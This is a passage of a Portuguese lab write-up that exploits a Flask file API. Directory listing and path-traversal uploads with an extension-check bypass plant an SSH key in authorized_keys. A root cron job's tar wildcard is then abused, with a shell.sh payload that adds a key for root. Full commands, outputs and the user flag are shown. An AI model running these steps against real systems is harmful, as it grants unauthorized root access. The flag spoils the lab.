### 5.2 — Explorando /file-list como um "ls remoto"

**Objetivo:** usar a rota de listagem para mapear o sistema de arquivos do alvo, à procura de pistas — principalmente, confirmar a hipótese do usuário `alfredo` e localizar uma pasta `.ssh` que possamos manipular.

```bash
curl -s "http://192.168.147.249:33414/file-list?dir=/tmp"
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `curl -s` | Requisição HTTP silenciosa (já explicado na Fase 3) | — |
| `"http://192.168.147.249:33414/file-list?dir=/tmp"` | URL da rota de listagem, com o parâmetro de querystring `dir` apontando para `/tmp` | Exatamente o exemplo dado pela própria documentação (`/help`) — ponto de partida óbvio |
| `?dir=/tmp` (querystring) | Um parâmetro de URL no formato `nome=valor`, precedido por `?` — é assim que o navegador/curl envia dados adicionais numa requisição GET | O servidor Flask lê esse valor (provavelmente via `request.args.get('dir')`) e o usa internamente, muito provavelmente numa chamada equivalente a `os.listdir(dir)` |
| Aspas duplas `" "` ao redor da URL | Impedem que o shell interprete caracteres especiais da URL (como `?`, `&`, `=`) como sintaxe do próprio shell | Sem aspas, o `?` poderia ser interpretado como um glob de shell (curinga de um único caractere) e o `&` poderia jogar o comando para segundo plano |

**Saída obtida:**

```json
["flask.tar.gz","systemd-private-0c7fad6e129b45c39aa0762612d7b03d-httpd.service-mjMDzW","systemd-private-0c7fad6e129b45c39aa0762612d7b03d-systemd-logind.service-ve1fMD","systemd-private-0c7fad6e129b45c39aa0762612d7b03d-ModemManager.service-P127VQ","vmware-root_784-2966103535","systemd-private-0c7fad6e129b45c39aa0762612d7b03d-chronyd.service-hs7WPF","systemd-private-0c7fad6e129b45c39aa0762612d7b03d-dbus-broker.service-XE62Fp","systemd-private-0c7fad6e129b45c39aa0762612d7b03d-systemd-resolved.service-O6dxPH","systemd-private-0c7fad6e129b45c39aa0762612d7b03d-systemd-oomd.service-tasz5j",".Test-unix",".font-unix",".XIM-unix",".ICE-unix",".X11-unix"]
```

**O que observar:** o primeiro item da lista é `flask.tar.gz` — um arquivo compactado que **não deveria existir sozinho** em `/tmp` a menos que algum processo automatizado o esteja gerando periodicamente (arquivo `.tar.gz` com nome referenciando "flask" — a própria aplicação que estamos explorando). Guardamos essa observação para investigar mais adiante (ela será a peça-chave da Fase 9). O resto da lista é ruído padrão de um sistema Linux/Fedora rodando normalmente (sockets do systemd, artefatos do VMware).

```bash
curl -s "http://192.168.147.249:33414/file-list?dir=/home"
```

**Saída obtida:**

```json
["alfredo"]
```

**Decisão tomada com base nisso:** a hipótese da Fase 5.1 se confirma — existe, de fato, um usuário chamado `alfredo` no sistema, igual ao nome do autor citado em `/info`. Este é agora nosso **usuário-alvo** para acesso inicial.

```bash
curl -s "http://192.168.147.249:33414/file-list?dir=/home/alfredo"
```

**Saída obtida:**

```json
[".bash_logout",".bash_profile",".bashrc","local.txt",".ssh","restapi",".bash_history"]
```

**O que observar:** dois itens saltam aos olhos:
- `local.txt` — muito provavelmente a **flag de usuário** deste laboratório (nome de flag não-padrão, conforme já visto em outras máquinas OffSec deste vault — nem sempre é `user.txt`).
- `.ssh` e `restapi` — duas pastas que merecem investigação imediata: `.ssh` pelo óbvio potencial de acesso remoto, e `restapi` porque provavelmente é o código-fonte da própria API que estamos explorando (o nome bate com o que a API se descreve).

```bash
curl -s "http://192.168.147.249:33414/file-list?dir=/home/alfredo/.ssh"
```

**Saída obtida:**

```json
["id_rsa","id_rsa.pub"]
```

**O que observar:** existe um par de chaves SSH (`id_rsa` privada e `id_rsa.pub` pública) já configurado para o usuário `alfredo` — mas **falta** o arquivo `authorized_keys`. É esse arquivo que o servidor SSH consulta para saber quais chaves públicas têm permissão de logar como aquele usuário sem senha. Sem ele, mesmo tendo a chave privada existente do alfredo (que não temos como ler, já que a API só lista nomes de arquivo, não baixa conteúdo), não há como logar via chave.

**Pergunta ofensiva que isso levanta:** "Se a API me deixa **listar** qualquer diretório do sistema, será que ela também me deixa **escrever** um arquivo em qualquer diretório — inclusive dentro de `/home/alfredo/.ssh/`, criando o `authorized_keys` que falta?" Essa pergunta direciona toda a Fase 6.

```bash
curl -s "http://192.168.147.249:33414/file-list?dir=/home/alfredo/restapi"
```

**Saída obtida:**

```json
["app.py","main.py","__pycache__"]
```

**O que observar:** confirma a hipótese — esta é a pasta com o código-fonte da própria API Flask (`app.py`, `main.py`, e a pasta de cache compilado `__pycache__` que o Python gera automaticamente). Guardamos este caminho: será central na Fase 9 (o cron que compacta esta pasta em `flask.tar.gz`, o mesmo arquivo notado em `/tmp` na primeira listagem desta fase).

```bash
curl -s "http://192.168.147.249:33414/file-list?dir=/"
```

**Saída obtida:**

```json
["boot","dev","proc","run","sys","tmp","etc","root","var","usr","bin","sbin","lib","lib64","home","media","mnt","opt","srv",".autorelabel"]
```

**O que observar:** confirmação final de que a rota `/file-list` não tem nenhuma restrição de caminho — conseguimos listar a raiz `/` do sistema de arquivos inteiro, incluindo a existência da pasta `/root`, sem qualquer autenticação. Isto é uma vulnerabilidade de **path traversal / falta de controle de acesso** por si só, mesmo antes de chegarmos ao upload.

**Decisão tomada com base em toda a Fase 5:** o próximo passo é testar se `POST /file-upload` sofre da mesma falta de restrição de caminho que `GET /file-list` — se sim, a estratégia é gravar nossa própria chave pública SSH como `/home/alfredo/.ssh/authorized_keys`.

---

## Fase 6 — Explorando o upload: path traversal + bypass de extensão

Esta é a fase mais longa porque envolve tentativa e erro real — vamos mostrar cada tentativa que **falhou** e o que cada mensagem de erro nos ensinou, não só o payload final que funcionou.

### 6.1 — Entendendo o formato exigido pelo endpoint

**Objetivo:** `/help` só disse que existe `POST /file-upload` — não disse em que formato o arquivo deve ser enviado. Requisições HTTP de upload de arquivo normalmente usam o formato `multipart/form-data`, onde cada "parte" do corpo da requisição tem um nome de campo (ex: `file`) e, se for um arquivo, também carrega um nome de arquivo próprio. Vamos primeiro mandar uma requisição vazia para ler a mensagem de erro — mensagens de erro de validação costumam revelar exatamente o que o servidor espera.

```bash
curl -s -X POST http://192.168.147.249:33414/file-upload
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-X POST` | Força o método HTTP da requisição a ser `POST` em vez do padrão `GET` | A documentação (`/help`) especifica explicitamente que este endpoint espera `POST` |
| (sem `-F`/`-d`) | Não enviamos nenhum corpo/campo junto | Propositalmente, para provocar o servidor a reclamar do que falta — a mensagem de erro é a nossa fonte de informação aqui |

**Saída obtida:**

```json
{"message":"No file part in the request"}
```

**O que observar:** a mensagem confirma que o servidor espera uma "file part" — linguagem típica do Flask quando o código verifica `if 'file' not in request.files`. Isso sugere fortemente que o nome do campo multipart é literalmente `file`.

### 6.2 — Primeira tentativa de upload (campo "file")

```bash
curl -s -X POST http://192.168.147.249:33414/file-upload -F "file=@/etc/hostname"
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-F "file=@/etc/hostname"` | Instrui o curl a montar uma requisição `multipart/form-data`, criando um campo chamado `file` cujo conteúdo é lido do arquivo local `/etc/hostname` (o `@` indica "ler deste caminho de arquivo", não "usar este texto literal") | Testar rapidamente com um arquivo qualquer já existente no meu Kali, só para ver a reação do servidor ao nome de campo `file` |

**Saída obtida:**

```json
{"message":"No filename part in the request"}
```

**O que observar:** progresso — a mensagem mudou de "No file part" para "No filename part". Isso quer dizer que o servidor **aceitou** que existe um campo `file`, mas está reclamando de outra coisa: falta a "filename part". Isso é estranho à primeira vista, porque o `-F "file=@/etc/hostname"` do curl **já preenche automaticamente** o atributo `filename` do multipart (com o valor `hostname`, tirado do nome do arquivo local). Isso é a nossa primeira pista de que o servidor não está olhando para o atributo `filename` embutido no multipart — ele deve estar procurando um **campo de formulário separado**, também chamado `filename`, como texto puro.

**Hipótese:** o código do servidor provavelmente é parecido com:
```python
file = request.files['file']
filename = request.form['filename']   # um campo de TEXTO separado, não o nome embutido do arquivo
```

### 6.3 — Testando a hipótese: nomes de campo alternativos

**Objetivo:** confirmar sistematicamente se `file` é mesmo o nome certo do campo de arquivo, testando variações rápidas.

```bash
for field in file upload filename files uploadfile myfile document; do
  RESP=$(curl -s -X POST http://192.168.147.249:33414/file-upload -F "${field}=@/tmp/test_upload.txt")
  echo "$field -> $RESP"
done
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `for field in file upload ...; do ... done` | Laço de shell testando cada nome de campo candidato | Em vez de testar um por um manualmente, automatizamos a varredura de possíveis nomes |
| `-F "${field}=@/tmp/test_upload.txt"` | Monta a requisição multipart usando o nome de campo da iteração atual (`$field`) | `${field}` é expandido pelo shell para o valor atual do laço a cada repetição |

**Saída obtida:**

```
file -> {"message":"No filename part in the request"}
upload -> {"message":"No file part in the request"}
filename -> {"message":"No file part in the request"}
files -> {"message":"No file part in the request"}
uploadfile -> {"message":"No file part in the request"}
myfile -> {"message":"No file part in the request"}
document -> {"message":"No file part in the request"}
```

**O que observar:** somente `file` produz a mensagem diferente ("No filename part", não "No file part") — confirmando que `file` é, de fato, o nome correto do campo de arquivo. Todos os outros nomes voltam ao erro genérico de "campo ausente", ou seja, o servidor nem reconhece esses nomes.

**Decisão tomada com base nisso:** o nome do campo de arquivo é `file` (confirmado); falta descobrir o nome do campo de texto separado que carrega o "filename" que o servidor exige.

### 6.4 — Encontrando o campo de texto "filename"

**Objetivo:** testar a hipótese da seção 6.2 diretamente — adicionar um segundo campo de formulário, de texto puro, chamado `filename`.

```bash
curl -s -X POST http://192.168.147.249:33414/file-upload -F "file=@/tmp/test_upload.txt" -F "filename=test_upload.txt"
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| Primeiro `-F "file=@/tmp/test_upload.txt"` | Campo de arquivo, como já confirmado na 6.3 | — |
| Segundo `-F "filename=test_upload.txt"` | **Sem o `@`** — isso faz o curl tratar o valor como **texto literal**, não como um caminho de arquivo a ser lido. Cria um segundo campo do formulário, de nome `filename`, cujo conteúdo é a string `test_upload.txt` | Testando a hipótese de que existe um campo de texto separado chamado `filename`, que é o que decide o nome/caminho de destino no servidor |

**Saída obtida:**

```json
{"message":"File successfully uploaded"}
```

**O que observar:** sucesso! O upload funcionou assim que incluímos o campo de texto `filename` separado. Isso confirma a hipótese: o servidor usa o valor deste campo de **texto** para decidir onde salvar o arquivo — não o nome de arquivo embutido no multipart.

**Confirmando o efeito colateral — o campo `filename` também controla o *caminho*, não só o nome:**

```bash
curl -s "http://192.168.147.249:33414/file-list?dir=/tmp" | grep -o "test_upload.txt"
```

**Saída obtida:** `test_upload.txt` (confirma que o arquivo foi salvo em `/tmp`, a pasta de trabalho padrão da API).

**Pergunta ofensiva imediata:** "Se este campo `filename` é um texto livre que define onde o arquivo é salvo, o que acontece se eu colocar `../` nele para tentar sair da pasta padrão?" Isso é o clássico teste de **path traversal**.

### 6.5 — Confirmando o path traversal

```bash
curl -s -X POST http://192.168.147.249:33414/file-upload -F "file=@/tmp/test_upload.txt" -F "filename=../home/alfredo/.ssh/traversal_test.txt"
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `filename=../home/alfredo/.ssh/traversal_test.txt` | Valor de texto contendo `../` (subir um nível de diretório) seguido de um caminho até a pasta `.ssh` do alfredo | Se o servidor concatenar este valor diretamente a um caminho base (ex: `os.path.join(BASE_DIR, filename)`), o `../` faria o caminho final "escapar" da pasta padrão e escrever em qualquer lugar do sistema, dependendo apenas das permissões do usuário que roda o processo Flask |

**Saída obtida:**

```json
{"message":"File successfully uploaded"}
```

Verificação:

```bash
curl -s "http://192.168.147.249:33414/file-list?dir=/home/alfredo/.ssh"
```

**Saída obtida:**

```json
["id_rsa","id_rsa.pub","traversal_test.txt"]
```

**O que observar:** `traversal_test.txt` agora aparece dentro de `/home/alfredo/.ssh/`, uma pasta bem distante da pasta de trabalho padrão (`/tmp`) — a prova definitiva de que o campo `filename` não sofre nenhuma sanitização contra `../`. Este é o mecanismo clássico de **path traversal**: o servidor confia cegamente no texto fornecido pelo cliente para montar um caminho de arquivo no disco, em vez de validar que o resultado final continua dentro de uma pasta permitida.

> **Analogia simples:** pense num prédio onde o porteiro aceita qualquer instrução do tipo "leve esta encomenda até o apartamento X" sem checar se "X" é um apartamento válido daquele prédio. Se alguém disser "suba um andar, desça dois, entre pela porta dos fundos do apartamento do síndico", um porteiro ingênuo simplesmente obedece ao trajeto, passo a passo, sem perceber que o destino final não deveria ser acessível. `../` é exatamente essa instrução de "suba/desça um andar" — cada ocorrência sobe um nível na árvore de pastas.

**Decisão tomada com base nisso:** agora sabemos que podemos escrever em `/home/alfredo/.ssh/`. O próximo objetivo é escrever especificamente um arquivo chamado `authorized_keys` contendo nossa própria chave pública SSH.

### 6.6 — Primeira tentativa de gravar authorized_keys — bloqueada pela whitelist de extensão

**Objetivo:** gerar um par de chaves SSH próprio e tentar enviá-lo diretamente como `authorized_keys`.

```bash
ssh-keygen -t ed25519 -f /tmp/pentest-40/id_ed25519_alfredo -N "" -C "pentest"
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-t ed25519` | Define o tipo/algoritmo da chave a ser gerada (Ed25519 é moderno, rápido e recomendado sobre RSA) | Qualquer algoritmo suportado pelo SSH serviria; Ed25519 é a escolha padrão atual por gerar chaves menores e mais rápidas de verificar |
| `-f /tmp/pentest-40/id_ed25519_alfredo` | Caminho e nome-base dos arquivos de chave a gerar (vai criar este arquivo com a chave privada e outro com `.pub` para a pública) | Nome descritivo para não confundir com outras chaves já existentes no Kali |
| `-N ""` | Define a senha ("passphrase") de proteção da chave privada como **vazia** | Facilita o uso automatizado via SSH sem precisar digitar senha a cada conexão — aceitável aqui porque é uma chave descartável de laboratório |
| `-C "pentest"` | Define um comentário embutido na chave pública (aparece no final da linha, só decorativo) | Identifica a origem da chave, útil se o `authorized_keys` acumular várias entradas |

Chave pública gerada (conteúdo usado nos próximos passos):

```
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIm6feZTVam510vqo3rM8WPaUf0X7vatmjZal3MoT5u1 pentest
```

Tentativa de upload direto:

```bash
curl -s -X POST http://192.168.147.249:33414/file-upload -F "file=@/tmp/pentest-40/id_ed25519_alfredo.pub" -F "filename=../home/alfredo/.ssh/authorized_keys"
```

**Saída obtida:**

```json
{"message":"Allowed file types are txt, pdf, png, jpg, jpeg, gif"}
```

**O que observar:** uma nova mensagem de erro, diferente de tudo que vimos até aqui — o servidor está validando a **extensão** do arquivo, e a lista de extensões aceitas não inclui `.pub` (extensão do nosso arquivo de chave pública). Este é um controle de segurança real que precisamos contornar.

**Pergunta ofensiva:** "Este check de extensão valida o **nome do arquivo real enviado no multipart** (o parâmetro `file`), ou o **campo de texto `filename`** que decide o destino? Já vimos que são coisas diferentes — o servidor pode estar confundindo os dois em algum lugar do código, e essa confusão pode ser explorável."

### 6.7 — Testando qual dos dois nomes é validado

**Teste 1 — nome do arquivo local `.txt` (válido), destino sem extensão nenhuma:**

```bash
curl -s -X POST http://192.168.147.249:33414/file-upload -F "file=@/tmp/test_upload.txt" -F "filename=../home/alfredo/.ssh/authorized_keys"
```

**Saída obtida:**

```json
{"message":"File successfully uploaded"}
```

Confirmação:

```bash
curl -s "http://192.168.147.249:33414/file-list?dir=/home/alfredo/.ssh"
```

**Saída obtida:**

```json
["id_rsa","id_rsa.pub","traversal_test.txt","authorized_keys"]
```

**O que observar — este é o ponto de virada de toda a exploração:** o upload funcionou mesmo com o destino `authorized_keys` **sem nenhuma extensão**! A diferença entre esta tentativa e a da seção 6.6 foi apenas o arquivo **local** enviado: desta vez usamos `/tmp/test_upload.txt` (extensão `.txt`, permitida) em vez do arquivo `.pub`. Isso prova, sem ambiguidade, que **a checagem de extensão valida o nome do arquivo local do campo `file` (o que o multipart chama de "nome original do upload"), não o valor do campo de texto `filename` que efetivamente decide o caminho de destino no disco.**

Isso é uma classe de vulnerabilidade conhecida como **confusão de validação** (ou "TOCTOU" leve de nomenclatura): o código valida um dado (nome de upload) mas usa outro dado, diferente e não validado, para a ação real (nome de destino). O desenvolvedor provavelmente escreveu uma validação assim (pseudo-código ilustrativo baseado no comportamento observado):

```python
if not allowed_extension(file.filename):     # valida o NOME ORIGINAL do arquivo enviado (ex: "chave.pub")
    return {"message": "Allowed file types are ..."}
destino = os.path.join(BASE_DIR, request.form['filename'])   # usa outro campo, sem validar path traversal NEM extensão
file.save(destino)
```

**Decisão final tomada com base nisso:** para gravar a chave pública como `authorized_keys`, o truque é simples — **renomear o arquivo local** para ter uma extensão permitida (ex: `.txt`), mantendo seu conteúdo intacto, e usar o campo `filename` normalmente para apontar ao destino real via path traversal. A validação de extensão olha para o nome do arquivo errado e nunca vê o verdadeiro destino.

### 6.8 — Upload final da chave pública como authorized_keys

```bash
cp /tmp/pentest-40/id_ed25519_alfredo.pub /tmp/pentest-40/pubkey.txt
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `cp origem destino` | Copia o arquivo, criando uma cópia idêntica com outro nome | Precisamos de um arquivo com **conteúdo** de chave pública, mas **extensão** `.txt` — copiar é mais simples e seguro do que renomear o original (mantém o arquivo `.pub` original intacto para referência) |

```bash
curl -s -X POST http://192.168.147.249:33414/file-upload -F "file=@/tmp/pentest-40/pubkey.txt" -F "filename=../home/alfredo/.ssh/authorized_keys"
```

> ⚠️ Este comando **sobrescreve** qualquer `authorized_keys` pré-existente no alvo (não havia nenhum neste caso, conforme a listagem da Fase 5, mas em outro cenário isso apagaria chaves legítimas já autorizadas — sempre um comando a usar com consciência do efeito destrutivo/irreversível sobre o arquivo de destino).

**Saída obtida:**

```json
{"message":"File successfully uploaded"}
```

**Decisão tomada com base nisso:** a chave pública foi gravada com sucesso no local correto, com o nome correto. O próximo passo natural é testar a conexão SSH usando a chave **privada** correspondente.

---

## Fase 7 — Acesso inicial via SSH e flag de usuário

**Objetivo:** conectar via SSH na porta 25022 (identificada na Fase 2), autenticando com a chave privada `id_ed25519_alfredo` cuja pública acabamos de instalar em `authorized_keys`.

```bash
ssh -i /tmp/pentest-40/id_ed25519_alfredo -p 25022 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null alfredo@192.168.147.249 "id; hostname; cat local.txt"
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-i /tmp/pentest-40/id_ed25519_alfredo` | Especifica qual arquivo de chave privada usar para autenticação (em vez da chave padrão `~/.ssh/id_rsa`) | É a chave que acabamos de gerar e cuja pública instalamos no alvo |
| `-p 25022` | Porta de conexão SSH | Porta real encontrada na Fase 2 (nmap) — o SSH não está na porta padrão 22 |
| `-o StrictHostKeyChecking=no` | Desativa a verificação estrita de host key (normalmente o SSH pergunta "yes/no" na primeira conexão a um host desconhecido) | Evita que o comando trave esperando confirmação interativa, já que estamos automatizando; aceitável em ambiente de laboratório descartável (⚠️ nunca desativar isso contra hosts de produção, pois remove uma proteção contra ataques man-in-the-middle) |
| `-o UserKnownHostsFile=/dev/null` | Não grava a chave do host num arquivo `known_hosts` real | Evita poluir o arquivo de known_hosts real do atacante com hosts de laboratório descartáveis |
| `alfredo@192.168.147.249` | Usuário e IP de destino | `alfredo` é o usuário confirmado na Fase 5; IP do alvo, mesmo de sempre |
| `"id; hostname; cat local.txt"` | Comando remoto a executar logo após a conexão, em vez de abrir um shell interativo | Automatiza três verificações de uma vez: `id` (quem sou), `hostname` (em qual máquina estou), `cat local.txt` (ler a flag já localizada na Fase 5, dentro do próprio diretório home do usuário) |
| `;` entre os três comandos | Executa os três comandos remotos em sequência, independente do resultado de cada um | Não há dependência entre eles — mesmo que um falhasse, os outros ainda rodariam |

**Saída obtida:**

```
Warning: Permanently added '[192.168.147.249]:25022' (ED25519) to the list of known hosts.
uid=1000(alfredo) gid=1000(alfredo) groups=1000(alfredo)
fedora
70de39ea7f68dfe1346565762d6b774b
```

**O que observar:** a autenticação por chave funcionou de primeira, sem senha — confirma toda a cadeia da Fase 6. `id` mostra que somos de fato `alfredo` (uid 1000, usuário comum, sem grupos privilegiados). `hostname` confirma que a máquina se chama `fedora` (bate com o Apache "Fedora" visto no nmap). E `cat local.txt` (executado no diretório home padrão, `/home/alfredo/`, para onde o SSH nos deixa por padrão) devolve a flag de usuário.

**🚩 Flag de usuário obtida:** `70de39ea7f68dfe1346565762d6b774b`

**Decisão tomada com base nisso:** obtivemos um shell remoto não-privilegiado. O próximo objetivo é escalar para root. Seguindo a regra de ouro do guia mestre deste vault ("o primeiro check pós-shell é sempre `sudo -l`"), começamos por aí.

---

## Fase 8 — Enumeração pós-exploração (sudo, cron, SUID)

**Objetivo:** rodar, nesta ordem, as checagens de privesc mais baratas e com maior retorno histórico: permissões de `sudo` sem senha, tarefas agendadas (`cron`) rodando como root, e binários com bit SUID.

> **Nota de transporte:** a partir daqui, todo comando abaixo é executado **dentro da sessão SSH remota**, como o usuário `alfredo` no alvo — não no Kali do atacante. Cada bloco de comando remoto é enviado através do mesmo `ssh -i ... alfredo@192.168.147.249 "comando"` já demonstrado na Fase 7; omitimos o prefixo `ssh ...` nos blocos abaixo por brevidade, mas o transporte é sempre o mesmo.

**Payload executado no alvo — não executar isoladamente no atacante:**

```bash
sudo -l 2>&1
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `sudo -l` | Lista quais comandos o usuário atual tem permissão de rodar como root via `sudo` (se houver alguma regra configurada em `/etc/sudoers`) | Checagem mais rápida e comum de privesc — funciona em boa parte dos laboratórios OffSec quando há alguma regra `NOPASSWD` mal configurada |
| `2>&1` | Redireciona a saída de erro padrão (stderr, descritor 2) para o mesmo destino da saída padrão (stdout, descritor 1) | Sem isso, se o comando gerar uma mensagem de erro (como de fato gerou), ela poderia não aparecer junto do restante da saída dependendo de como o terminal/pipeline captura os fluxos |

**Saída obtida:**

```
sudo: a terminal is required to read the password; either use the -S option to read from standard input or configure an askpass helper
sudo: a password is required
```

**O que observar:** sem sucesso por este caminho — o `sudo` exige uma senha que não temos, e nem há uma sessão de terminal interativa (TTY) disponível para digitá-la mesmo que a tivéssemos (a conexão SSH aqui foi usada em modo "comando único", não shell interativo completo). Isso não significa que a máquina não tenha uma regra de `sudo` sem senha — só que este comando específico não conseguiu verificar, por falta de TTY. Prosseguimos para a próxima checagem da lista.

**Payload executado no alvo:**

```bash
cat /etc/crontab
```

**Objetivo do `cat` aqui:** ler o arquivo de configuração central de tarefas agendadas do sistema (`cron`) — um dos lugares mais comuns onde processos automatizados rodam com privilégios elevados (tipicamente root), e por isso um alvo clássico de escalação de privilégio quando mal configurado.

**Saída obtida:**

```
SHELL=/bin/bash
PATH=/sbin:/bin:/usr/sbin:/usr/bin
MAILTO=root

# For details see man 4 crontabs

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name  command to be executed

*/1 * * * * root /usr/local/bin/backup-flask.sh
```

**O que observar:** a última linha é a informação-chave: `*/1 * * * * root /usr/local/bin/backup-flask.sh`. Na sintaxe de cron, os cinco primeiros campos definem a frequência (`*/1 * * * *` = a cada 1 minuto, em qualquer hora/dia/mês/dia-da-semana), o sexto campo (`root`) é o usuário sob o qual o comando roda, e o restante é o comando em si. Ou seja: **a cada minuto, como root, o sistema executa `/usr/local/bin/backup-flask.sh`.** O nome do script ("backup-flask") faz sentido com o `flask.tar.gz` já visto em `/tmp` na Fase 5 — a peça está se encaixando.

**Payload executado no alvo:**

```bash
cat /usr/local/bin/backup-flask.sh; ls -la /usr/local/bin/backup-flask.sh
```

**Saída obtida:**

```
#!/bin/sh
export PATH="/home/alfredo/restapi:$PATH"
cd /home/alfredo/restapi
tar czf /tmp/flask.tar.gz *

-rwxr-xr-x. 1 root root 106 Mar 28  2023 /usr/local/bin/backup-flask.sh
```

**O que observar — este é o momento decisivo da máquina inteira:** o script roda como **root** (confirmado pelo crontab) e faz duas coisas na pasta `/home/alfredo/restapi` (a pasta do código-fonte da API, já vista na Fase 5, que pertence a `alfredo` e é gravável por ele):
1. `cd /home/alfredo/restapi` — entra na pasta.
2. `tar czf /tmp/flask.tar.gz *` — compacta **tudo que estiver na pasta atual** (o `*` é um "glob" do shell, expandido **antes** de o `tar` sequer ser chamado, para a lista de todos os arquivos/pastas visíveis ali) num arquivo `.tar.gz`.

**Pergunta ofensiva:** "Alfredo tem permissão de escrita nesta pasta (confirmamos isso já pelas permissões listadas: `drwxr-xr-x` com dono `alfredo`, visto na Fase 5). Será que consigo criar arquivos com nomes tão especiais que, quando o `*` os expandir, o `tar` os interprete como **opções de linha de comando** em vez de nomes de arquivo?" Essa é exatamente a técnica de **tar wildcard injection** (também chamada de **Bash Gobbling** quando o próprio shell "engole" nomes de arquivo como se fossem tokens de comando).

Verificação rápida de permissão de escrita na pasta:

```bash
ls -la /home/alfredo/restapi/
```

**Saída obtida:**

```
total 8
drwxr-xr-x. 3 alfredo alfredo   54 Mar 28  2023 .
drwx------. 4 alfredo alfredo  127 Mar 28  2023 ..
-rw-r--r--. 1 alfredo alfredo  198 Mar 28  2023 app.py
-rw-r--r--. 1 alfredo alfredo 2509 Mar 28  2023 main.py
drwxr-xr-x. 2 alfredo alfredo   32 Mar 28  2023 __pycache__
```

**O que observar:** a pasta (`.`) tem permissão `drwxr-xr-x` com dono `alfredo` — como somos `alfredo` (confirmado no `id` da Fase 7), temos permissão de escrita nesta pasta (o `w` no grupo de permissões do dono). É exatamente a condição que a técnica de tar wildcard exige: **um processo privilegiado (root) rodando `tar` com `*` dentro de uma pasta que um usuário não-privilegiado controla.**

**Decisão final desta fase:** a Fase 9 vai explorar exatamente essa condição.

---

## Fase 9 — Escalação de privilégios: Tar Wildcard Injection / Bash Gobbling

### 9.1 — O mecanismo, explicado do zero

Antes do payload, é essencial entender **por que** isso funciona — sem isso, o comando parece "mágica".

**O que o glob `*` realmente faz:** quando você digita `tar czf arquivo.tar.gz *` no shell, o `*` **nunca chega até o programa `tar`** como o caractere `*`. O **shell** (bash/sh) expande o `*` **antes** de rodar o comando, substituindo-o pela lista de todos os arquivos/pastas do diretório atual, em ordem alfabética, separados por espaço. Ou seja, se a pasta contém `app.py`, `main.py` e `__pycache__`, o shell reescreve o comando internamente como:

```
tar czf arquivo.tar.gz __pycache__ app.py main.py
```

O `tar` nunca sabe que houve um `*` — ele só recebe uma lista de nomes de arquivo como argumentos de linha de comando.

**A vulnerabilidade:** o programa `tar` tem diversas opções de linha de comando que começam com `--` (dois hifens), como `--checkpoint` e `--checkpoint-action`. Se um **arquivo** dentro da pasta tiver um nome que **começa com `--`**, e esse arquivo entrar na expansão do `*`, o `tar` **não consegue diferenciar** "isto é o nome de um arquivo a compactar" de "isto é uma opção de configuração do próprio tar" — ele lê ambos da mesma lista de argumentos. Um nome de arquivo como `--checkpoint-action=exec=sh shell.sh` é interpretado pelo `tar` exatamente como se você tivesse digitado essa flag manualmente na linha de comando.

**As duas opções específicas usadas neste ataque:**

| Opção do tar | O que faz oficialmente | Como vira exploração |
|---|---|---|
| `--checkpoint=1` | Funcionalidade legítima do tar: exibe uma mensagem de progresso a cada N arquivos processados (aqui, a cada 1 arquivo) | Sozinha, inofensiva — mas é o "gatilho" que precisa estar presente para que `--checkpoint-action` seja avaliado |
| `--checkpoint-action=exec=COMANDO` | Funcionalidade legítima do tar: permite executar um comando arbitrário toda vez que um checkpoint é atingido (originalmente pensado para logging/notificação) | Aqui usamos para rodar `sh shell.sh` — como o `tar` inteiro está rodando como **root** (via cron), o comando executado por esta opção **também roda como root** |

> **Por que o nome "Bash Gobbling"?** Porque o mecanismo central é o **shell "engolindo" (gobbling)** nomes de arquivo criados por um usuário sem privilégio e entregando-os, já expandidos, como argumentos de linha de comando para um processo que roda com privilégio mais alto — o próprio ato de expansão do glob é o que "contrabandeia" as opções maliciosas para dentro do comando privilegiado.

**Analogia simples:** imagine uma lista de compras onde cada item é lido em voz alta por um assistente (o shell) e depois entregue a um gerente (o tar) que executa cada item. Se alguém desliza um papel na lista que diz "ao terminar de ler a lista, dê as chaves do cofre para o portador" e o gerente segue instruções escritas em qualquer papel da pilha sem diferenciar "isso é um produto para comprar" de "isso é uma instrução operacional", a pessoa que inseriu o papel manipula o gerente sem nunca ter autoridade direta sobre o cofre.

### 9.2 — Construindo os dois arquivos-gatilho e o payload

**Objetivo:** criar, dentro de `/home/alfredo/restapi` (pasta gravável por `alfredo`, processada pelo cron root), os dois arquivos com nomes especiais que o `tar` vai interpretar como opções, mais um terceiro arquivo real (`shell.sh`) contendo o comando que queremos rodar como root.

**Payload executado no alvo (via SSH, como alfredo) — não executar isoladamente no atacante:**

```bash
cd /home/alfredo/restapi && \
cat > shell.sh <<'EOF'
#!/bin/sh
mkdir -p /root/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIm6feZTVam510vqo3rM8WPaUf0X7vatmjZal3MoT5u1 pentest' >> /root/.ssh/authorized_keys
chmod 700 /root/.ssh
chmod 600 /root/.ssh/authorized_keys
EOF
chmod +x shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
ls -la
```

| Parâmetro/trecho | O que faz | Por que usamos aqui |
|---|---|---|
| `cd /home/alfredo/restapi` | Muda o diretório de trabalho da sessão para a pasta-alvo | É exatamente a pasta que o script root vai processar — precisamos criar os arquivos ali |
| `&&` | Executa o comando seguinte **somente se** o `cd` teve sucesso | Se a pasta não existisse ou não pudéssemos entrar nela, não faria sentido continuar |
